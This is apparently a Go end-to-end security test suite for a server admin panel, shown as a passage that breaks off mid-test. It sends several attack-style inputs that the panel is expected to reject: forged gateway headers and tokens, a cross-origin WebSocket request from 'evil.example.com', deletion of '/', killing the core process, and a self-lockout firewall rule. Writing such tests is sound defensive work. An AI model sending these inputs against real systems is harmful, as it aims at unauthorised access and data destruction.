package gateway_test

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/http/httptest"
	"os"
	osexec "os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/coder/websocket"

	"github.com/NotPeppa/ZeroPanel/internal/auth"
	"github.com/NotPeppa/ZeroPanel/internal/config"
	"github.com/NotPeppa/ZeroPanel/internal/gateway"
	"github.com/NotPeppa/ZeroPanel/internal/ipc"
	"github.com/NotPeppa/ZeroPanel/internal/module"
	"github.com/NotPeppa/ZeroPanel/internal/module/appstore"
	"github.com/NotPeppa/ZeroPanel/internal/module/cert"
	cronMod "github.com/NotPeppa/ZeroPanel/internal/module/cron"
	"github.com/NotPeppa/ZeroPanel/internal/module/database"
	"github.com/NotPeppa/ZeroPanel/internal/module/docker"
	"github.com/NotPeppa/ZeroPanel/internal/module/files"
	"github.com/NotPeppa/ZeroPanel/internal/module/firewall"
	"github.com/NotPeppa/ZeroPanel/internal/module/overview"
	phpMod "github.com/NotPeppa/ZeroPanel/internal/module/php"
	"github.com/NotPeppa/ZeroPanel/internal/module/process"
	"github.com/NotPeppa/ZeroPanel/internal/module/service"
	"github.com/NotPeppa/ZeroPanel/internal/module/terminal"
	"github.com/NotPeppa/ZeroPanel/internal/module/website"
	"github.com/NotPeppa/ZeroPanel/internal/node"
	"github.com/NotPeppa/ZeroPanel/internal/security"
	"github.com/NotPeppa/ZeroPanel/internal/server"
	"github.com/NotPeppa/ZeroPanel/internal/store"
	sysExec "github.com/NotPeppa/ZeroPanel/internal/system/exec"
	"github.com/NotPeppa/ZeroPanel/internal/system/platform"
	"github.com/NotPeppa/ZeroPanel/internal/task"
	"github.com/NotPeppa/ZeroPanel/internal/uptime"
)

type testHarness struct {
	cfgPath        string
	cfg            *config.Config
	store          *store.Store
	verifier       *ipc.TokenVerifier
	gw             *gateway.Gateway
	ts             *httptest.Server
	sockCli        *http.Client
	fileRoot       string
	dockerSockPath string
}

func setupTestHarness(t *testing.T, rollbackTimeout time.Duration) *testHarness {
	t.Helper()
	shortTmp, err := os.MkdirTemp("/tmp", "zp-e2e-*")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(shortTmp) })

	cfg, err := config.Default()
	if err != nil {
		t.Fatal(err)
	}
	tcpLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen tcp ephemeral port: %v", err)
	}
	cfg.Server.Listen = "127.0.0.1"
	cfg.Server.Port = tcpLn.Addr().(*net.TCPAddr).Port
	cfg.Server.TLSMode = "off"
	cfg.Server.Entry = "/sec99entry"
	cfg.Paths.DataDir = filepath.Join(shortTmp, "data")
	cfg.Paths.LogDir = filepath.Join(shortTmp, "log")
	cfg.Paths.RunDir = filepath.Join(shortTmp, "run")
	_ = os.MkdirAll(cfg.Paths.RunDir, 0o750)
	cfgPath := filepath.Join(shortTmp, "config.toml")
	if err := cfg.Save(cfgPath); err != nil {
		t.Fatal(err)
	}

	masterKey, err := security.LoadOrCreateSecretKey(cfg.SecretKeyPath())
	if err != nil {
		t.Fatal(err)
	}
	sealBox, err := security.NewSealBox(masterKey)
	if err != nil {
		t.Fatal(err)
	}

	st, err := store.Open(cfg.DBPath())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })

	pwHash, err := security.HashPassword("InitPass#2026")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := st.CreateUser(context.Background(), "admin", pwHash); err != nil {
		t.Fatal(err)
	}

	idPriv, err := security.LoadOrCreateIdentityKey(cfg.IdentityKeyPath())
	if err != nil {
		t.Fatal(err)
	}
	issuer := ipc.NewTokenIssuer(idPriv)
	verifier := ipc.NewTokenVerifier(issuer.PublicKey(), "local")

	logger := slog.New(slog.NewTextHandler(io.Discard, nil))
	plat := platform.Detect(logger)
	startedAt := time.Now()
	authSvc := auth.NewService(st, sealBox)

	fileRoot := filepath.Join(shortTmp, "fsroot")
	_ = os.MkdirAll(fileRoot, 0o755)

	ovMod := overview.New(plat, cfg, st, startedAt, func() int { return 12345 })
	taskMgr := task.NewManager(st, cfg.Paths.LogDir)
	runner := sysExec.NewRunner(logger)
	webMod := website.New(plat, cfg, st, taskMgr, runner)
	certMod := cert.New(cfg, st, sealBox, taskMgr, webMod.ReloadActiveEngine)

	dockerSockPath := filepath.Join(shortTmp, "run", "mock-docker.sock")

	mods := []module.Module{
		ovMod,
		files.New(st, fileRoot),
		terminal.New(cfg, st, authSvc, 10*time.Second),
		process.New(st),
		service.New(plat, st),
		cronMod.New(plat, cfgPath, cfg, st),
		firewall.New(plat, cfg, st),
		phpMod.New(plat, cfg, st, taskMgr),
		appstore.New(plat, cfg, st, sealBox, taskMgr, runner),
		database.New(plat, cfg, st, sealBox, taskMgr, runner),
		docker.New(plat, cfg, st, authSvc, taskMgr, runner, docker.Options{
			SocketPath:  dockerSockPath,
			IdleTimeout: 10 * time.Second,
			ExecCommandFunc: func(containerID, shell string) *osexec.Cmd {
				return osexec.Command("/bin/sh", "-c", "printf 'CONTAINER_ID=%s\\r\\n' \"$1\"; cat", "sh", containerID)
			},
			ComposeActionFunc: func(ctx context.Context, proj *store.ComposeProject, action string, logOut io.Writer) error {
				_, _ = fmt.Fprintf(logOut, "[mock-compose] project=%s action=%s dir=%s\n", proj.Name, action, proj.DirPath)
				return nil
			},
		}),
		webMod,
		certMod,
	}
	modCtx, modCancel := context.WithCancel(context.Background())
	for _, m := range mods {
		_ = m.Start(modCtx)
	}
	t.Cleanup(func() {
		modCancel()
		for _, m := range mods {
			_ = m.Stop(context.Background())
		}
	})

	gw, err := gateway.New(cfg, logger)
	if err != nil {
		t.Fatalf("gateway.New: %v", err)
	}

	coreSrv := server.NewCoreServer(server.Options{
		ConfigPath:         cfgPath,
		Config:             cfg,
		Store:              st,
		Auth:               authSvc,
		Issuer:             issuer,
		Verifier:           verifier,
		Platform:           plat,
		Tasks:              taskMgr,
		Modules:            mods,
		Logger:             logger,
		StartedAt:          startedAt,
		GatewayUID:         uint32(os.Geteuid()),
		GatewayPIDFunc:     func() int { return 12345 },
		ReloadGatewayFunc:  func(nextCfg *config.Config) error { gw.UpdateConfig(nextCfg); return nil },
		DisconnectNodeFunc: gw.TunnelHub().Disconnect,
		RollbackTimeout:    rollbackTimeout,
		AllowSameUIDAdmin:  true,
	})
	certMod.SetRemoteDispatch(coreSrv.DispatchRemoteNode)

	unixLn, err := net.Listen("unix", cfg.CoreSocketPath())
	if err != nil {
		t.Fatalf("listen unix core.sock: %v", err)
	}
	t.Cleanup(func() { _ = unixLn.Close() })

	coreHTTP := coreSrv.HTTPServer()
	go func() { _ = coreHTTP.Serve(unixLn) }()
	t.Cleanup(func() { _ = coreHTTP.Close() })

	ts := httptest.NewUnstartedServer(gw)
	ts.Listener = tcpLn
	ts.Start()
	t.Cleanup(ts.Close)

	sockCli := &http.Client{
		Transport: &http.Transport{
			DialContext: func(ctx context.Context, _, _ string) (net.Conn, error) {
				var d net.Dialer
				return d.DialContext(ctx, "unix", cfg.CoreSocketPath())
			},
		},
	}

	return &testHarness{
		cfgPath:        cfgPath,
		cfg:            cfg,
		store:          st,
		verifier:       verifier,
		gw:             gw,
		ts:             ts,
		sockCli:        sockCli,
		fileRoot:       fileRoot,
		dockerSockPath: dockerSockPath,
	}
}

func TestPrivilegeSeparatedGatewayToCoreFlow(t *testing.T) {
	h := setupTestHarness(t, 5*time.Second)

	// 1. Verify Gateway peer CANNOT invoke /_cli/* endpoints on core.sock
	forgedCLIReq, _ := http.NewRequest("GET", "http://core/_cli/status", nil)
	forgedCLIReq.Header.Set(ipc.HeaderPeerRole, "gateway")
	forgedCLIResp, err := h.sockCli.Do(forgedCLIReq)
	if err != nil {
		t.Fatal(err)
	}
	_ = forgedCLIResp.Body.Close()
	if forgedCLIResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected Gateway call to /_cli/status to return 403, got %d", forgedCLIResp.StatusCode)
	}

	// 2. Verify Gateway peer CANNOT call protected Core API without signed Ed25519 identity token
	forgedAPIReq, _ := http.NewRequest("GET", "http://core/api/v1/auth/me", nil)
	forgedAPIReq.Header.Set(ipc.HeaderPeerRole, "gateway")
	forgedAPIReq.Header.Set(ipc.HeaderIdentityToken, "forged.token")
	forgedAPIResp, err := h.sockCli.Do(forgedAPIReq)
	if err != nil {
		t.Fatal(err)
	}
	_ = forgedAPIResp.Body.Close()
	if forgedAPIResp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected forged identity token to return 401, got %d", forgedAPIResp.StatusCode)
	}

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	// 3. Requests without safety entry prefix MUST return empty 404 (§10.1 & §11)
	for _, badPath := range []string{"/", "/login", "/api/v1/auth/me", "/wrongentry/"} {
		resp, err := browser.Get(h.ts.URL + badPath)
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusNotFound || len(body) != 0 {
			t.Fatalf("path %s expected empty 404, got status=%d body=%q", badPath, resp.StatusCode, string(body))
		}
	}

	// 4. Unauthenticated API call under valid safety entry must return 401
	unauthResp, err := browser.Get(h.ts.URL + h.cfg.Server.Entry + "/api/v1/nodes/local/overview")
	if err != nil {
		t.Fatal(err)
	}
	_ = unauthResp.Body.Close()
	if unauthResp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected 401 before login, got %d", unauthResp.StatusCode)
	}

	// 5. Login via Gateway -> Core
	loginBody, _ := json.Marshal(map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	loginResp, err := browser.Post(h.ts.URL+h.cfg.Server.Entry+"/api/v1/auth/login", "application/json", bytes.NewReader(loginBody))
	if err != nil {
		t.Fatal(err)
	}
	var loginData struct {
		CSRFToken string `json:"csrf_token"`
	}
	_ = json.NewDecoder(loginResp.Body).Decode(&loginData)
	_ = loginResp.Body.Close()
	if loginResp.StatusCode != http.StatusOK || loginData.CSRFToken == "" {
		t.Fatalf("login failed: status=%d csrf=%q", loginResp.StatusCode, loginData.CSRFToken)
	}

	// 6. Authenticated overview request succeeds via /_auth/check -> Ed25519 token -> Core
	ovResp, err := browser.Get(h.ts.URL + h.cfg.Server.Entry + "/api/v1/nodes/local/overview")
	if err != nil {
		t.Fatal(err)
	}
	_ = ovResp.Body.Close()
	if ovResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 overview after login, got %d", ovResp.StatusCode)
	}

	// 7. State-changing POST without X-CSRF-Token must fail with 403, and succeed with X-CSRF-Token
	pwChangeBody, _ := json.Marshal(map[string]string{
		"current_password": "InitPass#2026",
		"new_password":     "NewStrongPass#2027",
	})
	noCSRFResp, err := browser.Post(h.ts.URL+h.cfg.Server.Entry+"/api/v1/auth/password", "application/json", bytes.NewReader(pwChangeBody))
	if err != nil {
		t.Fatal(err)
	}
	_ = noCSRFResp.Body.Close()
	if noCSRFResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 without CSRF header, got %d", noCSRFResp.StatusCode)
	}

	withCSRFReq, _ := http.NewRequest("POST", h.ts.URL+h.cfg.Server.Entry+"/api/v1/auth/password", bytes.NewReader(pwChangeBody))
	withCSRFReq.Header.Set("Content-Type", "application/json")
	withCSRFReq.Header.Set(auth.HeaderCSRFToken, loginData.CSRFToken)
	withCSRFResp, err := browser.Do(withCSRFReq)
	if err != nil {
		t.Fatal(err)
	}
	_ = withCSRFResp.Body.Close()
	if withCSRFResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 password change with CSRF header, got %d", withCSRFResp.StatusCode)
	}
}

func TestM2SecurityBaseline2FAAPIKeyAndAutoRollback(t *testing.T) {
	h := setupTestHarness(t, 200*time.Millisecond)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, baseURL+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	// 1. Initial login
	resp, loginRes := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: %d", resp.StatusCode)
	}
	csrf := loginRes["csrf_token"].(string)

	// 2. Age session's reverified_at past 10m -> verify REVERIFY_REQUIRED -> reverify -> succeed
	sessions, _ := h.store.ListSessionsByUser(context.Background(), 1)
	if len(sessions) != 1 {
		t.Fatalf("expected 1 session, got %d", len(sessions))
	}
	_ = h.store.UpdateSessionReverified(context.Background(), sessions[0].ID, time.Now().Add(-15*time.Minute))

	setupDenied, errBody := doJSON("POST", "/security/2fa/setup", csrf, map[string]any{})
	if setupDenied.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 REVERIFY_REQUIRED, got %d (%v)", setupDenied.StatusCode, errBody)
	}
	userDenied, _ := doJSON("POST", "/auth/username", csrf, map[string]string{"new_username": "thek_admin"})
	if userDenied.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 REVERIFY_REQUIRED on POST /auth/username before reverify, got %d", userDenied.StatusCode)
	}

	revResp, _ := doJSON("POST", "/auth/reverify", csrf, map[string]string{"password": "InitPass#2026"})
	if revResp.StatusCode != http.StatusOK {
		t.Fatalf("expected reverify 200, got %d", revResp.StatusCode)
	}

	// Verify Web admin username change preserves active session and updates /auth/me immediately
	renResp, renData := doJSON("POST", "/auth/username", csrf, map[string]string{"new_username": "thek_admin"})
	if renResp.StatusCode != http.StatusOK || renData["username"] != "thek_admin" {
		t.Fatalf("POST /auth/username failed: %d (%v)", renResp.StatusCode, renData)
	}
	_, meAfterRename := doJSON("GET", "/auth/me", "", nil)
	if meAfterRename["user"].(map[string]any)["username"] != "thek_admin" {
		t.Fatalf("expected /auth/me username=thek_admin, got %v", meAfterRename)
	}
	// Restore username to "admin" for subsequent 2FA login flow in this test
	_, _ = doJSON("POST", "/auth/username", csrf, map[string]string{"new_username": "admin"})

	// 3. Setup & Enable 2FA + capture recovery codes
	setupOK, setupData := doJSON("POST", "/security/2fa/setup", csrf, map[string]any{})
	if setupOK.StatusCode != http.StatusOK {
		t.Fatalf("expected 2fa setup 200, got %d", setupOK.StatusCode)
	}
	secret := setupData["secret"].(string)
	code, err := security.GenerateTOTPCode(secret, time.Now())
	if err != nil {
		t.Fatal(err)
	}

	enableResp, enableData := doJSON("POST", "/security/2fa/enable", csrf, map[string]string{
		"secret": secret,
		"code":   code,
	})
	if enableResp.StatusCode != http.StatusOK {
		t.Fatalf("enable 2fa failed: %d (%v)", enableResp.StatusCode, enableData)
	}
	rawRecCodes := enableData["recovery_codes"].([]any)
	if len(rawRecCodes) != 8 {
		t.Fatalf("expected 8 recovery codes, got %d", len(rawRecCodes))
	}
	firstRecovery := rawRecCodes[0].(string)

	// 4. Create API Key, test Bearer auth without Cookie/CSRF, then delete API Key
	keyResp, keyData := doJSON("POST", "/api-keys", csrf, map[string]any{
		"name":     "ci-runner",
		"ttl_days": 30,
	})
	if keyResp.StatusCode != http.StatusCreated {
		t.Fatalf("create api key failed: %d (%v)", keyResp.StatusCode, keyData)
	}
	plainKey := keyData["key"].(string)
	keyID := int64(keyData["item"].(map[string]any)["id"].(float64))

	apiCli := &http.Client{}
	bearerReq, _ := http.NewRequest("GET", baseURL+"/nodes/local/overview", nil)
	bearerReq.Header.Set("Authorization", "Bearer "+plainKey)
	bearerResp, err := apiCli.Do(bearerReq)
	if err != nil {
		t.Fatal(err)
	}
	_ = bearerResp.Body.Close()
	if bearerResp.StatusCode != http.StatusOK {
		t.Fatalf("expected API Key Bearer request 200, got %d", bearerResp.StatusCode)
	}

	delKeyResp, _ := doJSON("DELETE", fmt.Sprintf("/api-keys/%d", keyID), csrf, nil)
	if delKeyResp.StatusCode != http.StatusOK {
		t.Fatalf("delete api key failed: %d", delKeyResp.StatusCode)
	}
	bearerResp2, _ := apiCli.Do(bearerReq)
	_ = bearerResp2.Body.Close()
	if bearerResp2.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected revoked API Key to return 401, got %d", bearerResp2.StatusCode)
	}

	// 5. Test 60s (200ms in test) Auto-Rollback when locking self out via IP whitelist (§10.8)
	lockoutResp, lockoutData := doJSON("POST", "/settings/panel", csrf, map[string]any{
		"ip_whitelist": "198.51.100.99",
	})
	if lockoutResp.StatusCode != http.StatusOK {
		t.Fatalf("apply panel settings failed: %d (%v)", lockoutResp.StatusCode, lockoutData)
	}

	// Immediately locked out from 127.0.0.1!
	blockedResp, _ := doJSON("GET", "/auth/me", "", nil)
	if blockedResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 IP_NOT_ALLOWED while locked out, got %d", blockedResp.StatusCode)
	}

	// Wait for auto-rollback timer (200ms) to fire without confirmation
	time.Sleep(320 * time.Millisecond)

	recoveredResp, _ := doJSON("GET", "/auth/me", "", nil)
	if recoveredResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 after auto-rollback restored previous whitelist, got %d", recoveredResp.StatusCode)
	}

	// 6. Logout and verify 2FA login + single-use recovery code login
	_, _ = doJSON("POST", "/auth/logout", csrf, nil)

	step1Resp, step1Data := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if step1Resp.StatusCode != http.StatusOK || step1Data["mfa_required"] != true {
		t.Fatalf("expected mfa_required=true, got %d %v", step1Resp.StatusCode, step1Data)
	}

	// Login with single-use recovery code succeeds once
	recLoginResp, recLoginData := doJSON("POST", "/auth/login", "", map[string]string{
		"username":  "admin",
		"password":  "InitPass#2026",
		"totp_code": firstRecovery,
	})
	if recLoginResp.StatusCode != http.StatusOK || recLoginData["csrf_token"] == nil {
		t.Fatalf("expected recovery code login to succeed, got %d %v", recLoginResp.StatusCode, recLoginData)
	}
	csrf2 := recLoginData["csrf_token"].(string)
	_, _ = doJSON("POST", "/auth/logout", csrf2, nil)

	// Reusing the same recovery code must fail
	reuseResp, _ := doJSON("POST", "/auth/login", "", map[string]string{
		"username":  "admin",
		"password":  "InitPass#2026",
		"totp_code": firstRecovery,
	})
	if reuseResp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected reused recovery code to fail with 401, got %d", reuseResp.StatusCode)
	}
}

func TestM3MonitorWSFilesTerminalPTYAndProcess(t *testing.T) {
	h := setupTestHarness(t, 5*time.Second)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"
	wsBaseURL := "ws" + strings.TrimPrefix(h.ts.URL, "http") + h.cfg.Server.Entry + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	// 1. Login
	loginPayload, _ := json.Marshal(map[string]string{"username": "admin", "password": "InitPass#2026"})
	loginResp, err := browser.Post(baseURL+"/auth/login", "application/json", bytes.NewReader(loginPayload))
	if err != nil || loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: err=%v", err)
	}
	var loginRes struct {
		CSRFToken string `json:"csrf_token"`
	}
	_ = json.NewDecoder(loginResp.Body).Decode(&loginRes)
	_ = loginResp.Body.Close()

	// 2. Verify CSWSH protection rejects cross-origin WebSocket upgrade
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()

	badOriginHdr := http.Header{}
	badOriginHdr.Set("Origin", "https://evil.example.com")
	_, badWSResp, err := websocket.Dial(ctx, wsBaseURL+"/nodes/local/ws/monitor", &websocket.DialOptions{
		HTTPClient: browser,
		HTTPHeader: badOriginHdr,
	})
	if err == nil {
		t.Fatal("expected cross-origin WebSocket upgrade to fail")
	}
	if badWSResp != nil {
		_ = badWSResp.Body.Close()
		if badWSResp.StatusCode != http.StatusForbidden {
			t.Fatalf("expected 403 ORIGIN_MISMATCH, got %d", badWSResp.StatusCode)
		}
	}

	// 3. Connect authenticated /ws/monitor and verify immediate live snapshot + history API
	monConn, _, err := websocket.Dial(ctx, wsBaseURL+"/nodes/local/ws/monitor", &websocket.DialOptions{
		HTTPClient: browser,
	})
	if err != nil {
		t.Fatalf("dial ws/monitor failed: %v", err)
	}
	_, msgBytes, err := monConn.Read(ctx)
	_ = monConn.Close(websocket.StatusNormalClosure, "done")
	if err != nil || !strings.Contains(string(msgBytes), `"core_pid"`) {
		t.Fatalf("unexpected ws/monitor snapshot: err=%v msg=%s", err, string(msgBytes))
	}

	histResp, err := browser.Get(baseURL + "/nodes/local/monitor/history?range=1h")
	if err != nil || histResp.StatusCode != http.StatusOK {
		t.Fatalf("history API failed: err=%v", err)
	}
	_ = histResp.Body.Close()

	// 4. Chunked file upload -> read content -> compress -> delete root blocked
	for i, part := range []string{"Hello ", "Chunked World!"} {
		uReq, _ := http.NewRequest("POST",
			fmt.Sprintf("%s/nodes/local/files/upload/chunk?dir=/&name=greet.txt&upload_id=u1&index=%d&total=2", baseURL, i),
			strings.NewReader(part))
		uReq.Header.Set(auth.HeaderCSRFToken, loginRes.CSRFToken)
		uResp, err := browser.Do(uReq)
		if err != nil || uResp.StatusCode != http.StatusOK {
			t.Fatalf("upload chunk %d failed: err=%v", i, err)
		}
		_ = uResp.Body.Close()
	}

	contentResp, err := browser.Get(baseURL + "/nodes/local/files/content?path=/greet.txt")
	if err != nil || contentResp.StatusCode != http.StatusOK {
		t.Fatalf("read uploaded file failed: err=%v", err)
	}
	var contentData struct {
		Content string `json:"content"`
	}
	_ = json.NewDecoder(contentResp.Body).Decode(&contentData)
	_ = contentResp.Body.Close()
	if contentData.Content != "Hello Chunked World!" {
		t.Fatalf("chunked upload content mismatch: %q", contentData.Content)
	}

	// Deleting "/" must be forbidden
	delRootBody, _ := json.Marshal(map[string]any{"paths": []string{"/"}})
	delReq, _ := http.NewRequest("POST", baseURL+"/nodes/local/files/delete", bytes.NewReader(delRootBody))
	delReq.Header.Set("Content-Type", "application/json")
	delReq.Header.Set(auth.HeaderCSRFToken, loginRes.CSRFToken)
	delResp, err := browser.Do(delReq)
	if err != nil {
		t.Fatal(err)
	}
	_ = delResp.Body.Close()
	if delResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 deleting root, got %d", delResp.StatusCode)
	}

	// 5. Real PTY WebSocket terminal execution + open/close audit log verification
	termConn, _, err := websocket.Dial(ctx, wsBaseURL+"/nodes/local/ws/terminal?cols=80&rows=24&record=1", &websocket.DialOptions{
		HTTPClient: browser,
	})
	if err != nil {
		t.Fatalf("dial ws/terminal failed: %v", err)
	}
	cmdJSON, _ := json.Marshal(map[string]string{
		"type": "input",
		"data": "printf 'ZP_PTY_%s\\n' 'VERIFIED_777' && exit\r",
	})
	if err := termConn.Write(ctx, websocket.MessageText, cmdJSON); err != nil {
		t.Fatalf("write pty input: %v", err)
	}

	var ptyOut bytes.Buffer
	for {
		_, chunk, rErr := termConn.Read(ctx)
		if len(chunk) > 0 {
			ptyOut.Write(chunk)
		}
		if strings.Contains(ptyOut.String(), "ZP_PTY_VERIFIED_777") {
			break
		}
		if rErr != nil {
			break
		}
	}
	_ = termConn.Close(websocket.StatusNormalClosure, "bye")
	if !strings.Contains(ptyOut.String(), "ZP_PTY_VERIFIED_777") {
		t.Fatalf("PTY output missing expected marker, got: %q", ptyOut.String())
	}

	// Poll up to 2s for deferred process cleanup & terminal.close audit write
	var openTotal, closeTotal int
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		_, openTotal, _ = h.store.QueryAuditLogs(ctx, 1, 10, "terminal.open", "success")
		_, closeTotal, _ = h.store.QueryAuditLogs(ctx, 1, 10, "terminal.close", "success")
		if openTotal >= 1 && closeTotal >= 1 {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if openTotal < 1 || closeTotal < 1 {
		t.Fatalf("expected terminal.open and terminal.close audit records, got open=%d close=%d", openTotal, closeTotal)
	}

	// 6. Process list & self-protection guard against killing Core's own PID
	procResp, err := browser.Get(baseURL + "/nodes/local/processes")
	if err != nil || procResp.StatusCode != http.StatusOK {
		t.Fatalf("processes list failed: err=%v", err)
	}
	_ = procResp.Body.Close()

	killSelfReq, _ := http.NewRequest("POST", fmt.Sprintf("%s/nodes/local/processes/%d/kill", baseURL, os.Getpid()), strings.NewReader(`{"signal":"TERM"}`))
	killSelfReq.Header.Set("Content-Type", "application/json")
	killSelfReq.Header.Set(auth.HeaderCSRFToken, loginRes.CSRFToken)
	killSelfResp, err := browser.Do(killSelfReq)
	if err != nil {
		t.Fatal(err)
	}
	_ = killSelfResp.Body.Close()
	if killSelfResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 SELF_PROTECTED when attempting to kill Core PID, got %d", killSelfResp.StatusCode)
	}
}

func TestM4SystemServicesCronFirewallSELinuxAndRepoTrust(t *testing.T) {
	h := setupTestHarness(t, 5*time.Second)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, baseURL+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	// Login
	loginResp, loginData := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: %d", loginResp.StatusCode)
	}
	csrf := loginData["csrf_token"].(string)

	// 1. Service management: verify self-service stop protection
	stopSelfResp, _ := doJSON("POST", "/nodes/local/services/zeropanel/stop", csrf, nil)
	if stopSelfResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 stopping zeropanel service via Web API, got %d", stopSelfResp.StatusCode)
	}

	// 2. Cron job: reject forbidden run_user ("nginx"), create valid job, verify crontab sync & manual run
	badCronResp, _ := doJSON("POST", "/nodes/local/cron", csrf, map[string]any{
		"name":     "bad-user-job",
		"schedule": "*/5 * * * *",
		"run_user": "nginx",
		"command":  "id",
	})
	if badCronResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 rejecting forbidden run_user=nginx, got %d", badCronResp.StatusCode)
	}

	createCronResp, createCronData := doJSON("POST", "/nodes/local/cron", csrf, map[string]any{
		"name":     "daily-health",
		"schedule": "*/10 * * * *",
		"run_user": "root",
		"command":  "printf 'M4_CRON_%s' 'SUCCESS'",
	})
	if createCronResp.StatusCode != http.StatusCreated {
		t.Fatalf("create cron job failed: %d (%v)", createCronResp.StatusCode, createCronData)
	}
	jobID := int64(createCronData["item"].(map[string]any)["id"].(float64))

	crontabBytes, err := os.ReadFile(filepath.Join(h.cfg.Paths.DataDir, "cron", "zeropanel.crontab"))
	if err != nil || !strings.Contains(string(crontabBytes), fmt.Sprintf("cron-run %d", jobID)) {
		t.Fatalf("expected rendered crontab containing cron-run %d, err=%v content=%q", jobID, err, string(crontabBytes))
	}

	runCronResp, runCronData := doJSON("POST", fmt.Sprintf("/nodes/local/cron/%d/run", jobID), csrf, nil)
	if runCronResp.StatusCode != http.StatusOK {
		t.Fatalf("manual cron run failed: %d", runCronResp.StatusCode)
	}
	runObj := runCronData["run"].(map[string]any)
	if runObj["status"] != "success" || !strings.Contains(runObj["output"].(string), "M4_CRON_SUCCESS") {
		t.Fatalf("unexpected cron run output: %v", runObj)
	}

	// 3. Firewall rules: block self-lockout on panel port, allow 80/tcp
	dropPanelPortResp, _ := doJSON("POST", "/nodes/local/firewall/rules", csrf, map[string]any{
		"rule_type":  "port",
		"action":     "drop",
		"proto":      "tcp",
		"port_range": fmt.Sprintf("%d", h.cfg.Server.Port),
	})
	if dropPanelPortResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 preventing self-lockout drop on panel port, got %d", dropPanelPortResp.StatusCode)
	}

	allowHTTPResp, allowHTTPData := doJSON("POST", "/nodes/local/firewall/rules", csrf, map[string]any{
		"rule_type":  "port",
		"action":     "allow",
		"proto":      "tcp",
		"port_range": "80",
		"remark":     "HTTP Web",
	})
	if allowHTTPResp.StatusCode != http.StatusCreated {
		t.Fatalf("allow 80/tcp rule failed: %d (%v)", allowHTTPResp.StatusCode, allowHTTPData)
	}
	fwID := int64(allowHTTPData["item"].(map[string]any)["id"].(float64))
	delFWResp, _ := doJSON("DELETE", fmt.Sprintf("/nodes/local/firewall/rules/%d", fwID), csrf, nil)
	if delFWResp.StatusCode != http.StatusOK {
		t.Fatalf("delete firewall rule failed: %d", delFWResp.StatusCode)
	}

	// 4. L1/L2/L3 Software Repository Trust & Consent (§8.1.1)
	// L2 vendor repo allowed directly
	l2Resp, _ := doJSON("POST", "/nodes/local/repos/check", csrf, map[string]any{"repo_id": "nginx-official"})
	if l2Resp.StatusCode != http.StatusOK {
